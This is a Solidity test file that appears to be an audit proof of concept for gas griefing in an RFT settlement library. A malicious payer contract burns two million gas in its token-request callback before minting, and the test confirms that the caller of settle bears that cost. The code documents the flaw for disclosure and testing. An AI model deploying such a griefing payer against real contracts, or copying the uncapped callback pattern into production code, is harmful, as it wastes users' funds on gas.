// SPDX-License-Identifier: GPL-2.0-or-later
pragma solidity ^0.8.17;

import { PRBTest } from "@prb/test/PRBTest.sol";
import { RFTLib, RFTPayer } from "src/Util/RFT.sol";
import { MintableERC20 } from "src/ERC/ERC20.u.sol";
import { Auto165 } from "src/ERC/Auto165.sol";

contract GasGriefingVictim {
    MintableERC20 public immutable token;

    constructor(MintableERC20 _token) {
        token = _token;
    }

    function settle(address payer, int256 amount) external returns (int256[] memory actualDeltas) {
        address[] memory tokens = new address[](1);
        tokens[0] = address(token);
        int256[] memory amounts = new int256[](1);
        amounts[0] = amount;
        (actualDeltas,) = RFTLib.settle(payer, tokens, amounts, "");
    }
}

contract GasGriefingPayer is RFTPayer, Auto165 {
    uint256 public immutable gasToBurn;
    uint256 public callbacks;

    constructor(uint256 _gasToBurn) {
        gasToBurn = _gasToBurn;
    }

    function tokenRequestCB(
        address[] calldata tokens,
        int256[] calldata requests,
        bytes calldata
    ) external returns (bytes memory) {
        uint256 startGas = gasleft();
        while (startGas - gasleft() < gasToBurn) {}

        ++callbacks;
        for (uint256 i = 0; i < tokens.length; ++i) {
            if (requests[i] > 0) {
                MintableERC20(tokens[i]).mint(msg.sender, uint256(requests[i]));
            }
        }
        return "";
    }
}

contract RFTGasGriefingPoC is PRBTest {
    function testMaliciousPayerCanGriefSettleCallerGas() public {
        MintableERC20 token = new MintableERC20("eth", "ETH");
        GasGriefingVictim victim = new GasGriefingVictim(token);
        GasGriefingPayer attacker = new GasGriefingPayer(2_000_000);

        uint256 gasBefore = gasleft();
        int256[] memory actualDeltas = victim.settle(address(attacker), 1 ether);
        uint256 gasUsed = gasBefore - gasleft();

        assertGte(gasUsed, 2_000_000, "payer forced the caller to spend over 2m gas");
        assertEq(attacker.callbacks(), 1, "uncapped payer callback executed");
        assertEq(actualDeltas[0], 1 ether, "settlement completed despite griefing");
        assertEq(token.balanceOf(address(victim)), 1 ether, "victim received payment");
    }
}
